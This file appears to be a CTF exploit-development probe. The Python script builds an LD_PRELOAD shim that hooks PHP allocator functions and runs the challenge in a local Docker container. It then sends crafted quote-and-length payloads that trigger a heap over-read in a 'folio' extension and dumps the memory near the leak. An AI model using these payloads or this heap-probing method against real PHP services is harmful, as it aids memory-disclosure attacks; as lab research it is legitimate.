#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import json
import re
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "77_add_assoc_overlap_dump.json"
TEXT_OUT = ROOT / "77_add_assoc_overlap_dump.out"
PRELOAD_C = WORK / "77_preload_add_assoc.c"
PRELOAD_SO = WORK / "77_preload_add_assoc.so"
CONTAINER = "xdd-codex08-addassoc"
REMOTE_LOG = "/tmp/codex77_addassoc.log"


def load_probe72():
    spec = importlib.util.spec_from_file_location("probe72", ROOT / "72_ldpreload_folio_alloc_logger.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe72")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_probe72()


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct ent { void *ptr; size_t size; };
static struct ent ents[8192];
static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;
static void *folio_name_ptr;
static int folio_alloc_count;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX77_LOG");
    if (!path || !*path) path = "/tmp/codex77_addassoc.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void map_del(void *ptr) {
    if (!ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) {
            ents[i].ptr = NULL;
            ents[i].size = 0;
            return;
        }
    }
}

static void map_set(void *ptr, size_t size) {
    if (!ptr) return;
    map_del(ptr);
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr) {
            ents[i].ptr = ptr;
            ents[i].size = size;
            return;
        }
    }
}

static void hex_dump(char *out, size_t outsz, const unsigned char *p, size_t n) {
    static const char hx[] = "0123456789abcdef";
    if (!p || outsz < 3) {
        if (outsz) out[0] = 0;
        return;
    }
    size_t maxn = (outsz - 1) / 2;
    if (n > maxn) n = maxn;
    for (size_t i = 0; i < n; i++) {
        out[i*2] = hx[p[i] >> 4];
        out[i*2 + 1] = hx[p[i] & 15];
    }
    out[n*2] = 0;
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static void dump_watch(const char *key, void *strptr) {
    if (!folio_name_ptr) return;
    char line[4096];
    char *w = line;
    size_t left = sizeof(line);
    unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
    int n = snprintf(w, left, "seq=%lu func=watch key=%s str=%p folio=%p entries=", seq, key ? key : "?", strptr, folio_name_ptr);
    if (n < 0 || (size_t)n >= left) return;
    w += n; left -= (size_t)n;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr || !ents[i].size) continue;
        long delta = (char *)ents[i].ptr - (char *)folio_name_ptr;
        if (delta < -256 || delta > 4096) continue;
        char dump[65];
        size_t dsz = ents[i].size < 32 ? ents[i].size : 32;
        hex_dump(dump, sizeof(dump), (const unsigned char *)ents[i].ptr, dsz);
        n = snprintf(w, left, "%p:%zu:%ld:%s,", ents[i].ptr, ents[i].size, delta, dump);
        if (n < 0 || (size_t)n >= left) break;
        w += n; left -= (size_t)n;
    }
    snprintf(w, left, "\n");
    write_line(line);
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        map_set(ret, size);
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_count >= 3) {
                folio_alloc_count = 0;
                folio_name_ptr = NULL;
            }
            if (folio_alloc_count == 0) folio_name_ptr = ret;
            folio_alloc_count++;
            char buf[256];
            unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
            snprintf(buf, sizeof(buf), "seq=%lu func=folio_emalloc idx=%d size=%zu ret=%p\n", seq, folio_alloc_count, size, ret);
            write_line(buf);
        }
        guard = 0;
    }
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    if (!guard) {
        guard = 1;
        map_del(ptr);
        map_set(ret, size);
        guard = 0;
    }
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    if (!guard) {
        guard = 1;
        map_del(ptr);
        guard = 0;
    }
    if (real_fn) real_fn(ptr);
}

void *add_assoc_str_ex(void *arg, const char *key, size_t key_len, void *str) {
    static void *(*real_fn)(void *, const char *, size_t, void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "add_assoc_str_ex");
    if (!guard) {
        guard = 1;
        char keybuf[64];
        size_t n = key_len < sizeof(keybuf) - 1 ? key_len : sizeof(keybuf) - 1;
        if (key && n) memcpy(keybuf, key, n);
        keybuf[n] = 0;
        dump_watch(keybuf, str);
        guard = 0;
    }
    return real_fn ? real_fn(arg, key, key_len, str) : NULL;
}
'''


WATCH_RE = re.compile(r"seq=(?P<seq>\d+) func=watch key=(?P<key>\S+) str=(?P<str>\S+) folio=(?P<folio>\S+) entries=(?P<entries>.*)")
FOLIO_RE = re.compile(r"seq=(?P<seq>\d+) func=folio_emalloc idx=(?P<idx>\d+) size=(?P<size>\d+) ret=(?P<ret>\S+)")


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run([
        "/Users/jeromequeck/CTF/sandbox/box", str(ROOT), "bash", "-lc",
        "gcc -shared -fPIC -O2 -Wall -Wextra -o work/77_preload_add_assoc.so work/77_preload_add_assoc.c -ldl",
    ], timeout=60)
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-dump", "xdd-codex08-liveness", "xdd-codex08-preload", "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run([
        "docker", "run", "-d", "--name", CONTAINER, "--platform", "linux/amd64",
        "-v", f"{PRELOAD_SO}:/tmp/codex77_preload.so:ro",
        "-e", "LD_PRELOAD=/tmp/codex77_preload.so",
        "-e", f"CODEX77_LOG={REMOTE_LOG}",
        "-e", "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
        "-e", "STAMP_DIFFICULTY=1",
        "-p", "28080:8080", "-p", "28081:8081",
        probe72.IMAGE,
    ], timeout=40)
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = probe72.req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.25)
    raise RuntimeError("add_assoc stack not ready")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    return docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20).stdout


def preview(hexstr: str) -> str:
    try:
        data = bytes.fromhex(hexstr)
    except ValueError:
        return ""
    return "".join(chr(b) if 32 <= b < 127 else "." for b in data)


def parse_entries(s: str) -> list[dict]:
    out = []
    for part in s.strip().strip(",").split(","):
        if not part:
            continue
        bits = part.split(":")
        if len(bits) != 4:
            continue
        ptr, size, delta, dump = bits
        out.append({"ptr": ptr, "size": int(size), "delta": int(delta), "dump": dump, "preview": preview(dump)})
    return out


def cases() -> list[tuple[str, bytes]]:
    return [
        ("known_raw_overread", b"''''" + (0x1800).to_bytes(2, "little")),
        ("quotes_len1800_q512", b"'" * 512 + (0x1800).to_bytes(2, "little")),
        ("quotes_len1800_q518", b"'" * 518 + (0x1800).to_bytes(2, "little")),
    ]


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = probe72.create_note(name, b"", f"codex77-{idx}")
            clear_log()
            status, headers, body = probe72.req(loc + "&" + urllib.parse.urlencode({"carry": "CARRY77"}), timeout=6)
            raw = read_log()
            (WORK / f"77_addassoc_{label}.log").write_text(raw)
            watches = []
            folio_allocs = []
            for line in raw.splitlines():
                m = WATCH_RE.match(line)
                if m:
                    d = m.groupdict()
                    d["seq"] = int(d["seq"])
                    d["entries"] = parse_entries(d["entries"])
                    watches.append(d)
                fm = FOLIO_RE.match(line)
                if fm:
                    fd = fm.groupdict()
                    fd["seq"] = int(fd["seq"])
                    fd["idx"] = int(fd["idx"])
                    fd["size"] = int(fd["size"])
                    folio_allocs.append(fd)
            text = body.decode("utf-8", "replace")
            results.append({
                "label": label,
                "status": status,
                "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))),
                "body_len": len(body),
                "body_amp039_count": text.count("&#039;"),
                "folio_allocs": folio_allocs,
                "watches": watches,
            })
    finally:
        stop_stack()

    summary = {"compile": compile_info, "start": start_info, "case_count": len(results), "results": results}
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = ["# add_assoc overlap dump", f"case_count={len(results)}"]
    for r in results:
        watch_summary = []
        for w in r["watches"]:
            interesting = [e for e in w["entries"] if 0 < e["delta"] <= 4096]
            watch_summary.append({"key": w["key"], "interesting": interesting[:6]})
        lines.append(
            f"{r['label']}: status={r['status']} normal_nonce={r['normal_nonce']} "
            f"body_amp039={r['body_amp039_count']} folio={r['folio_allocs']} watches={watch_summary}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
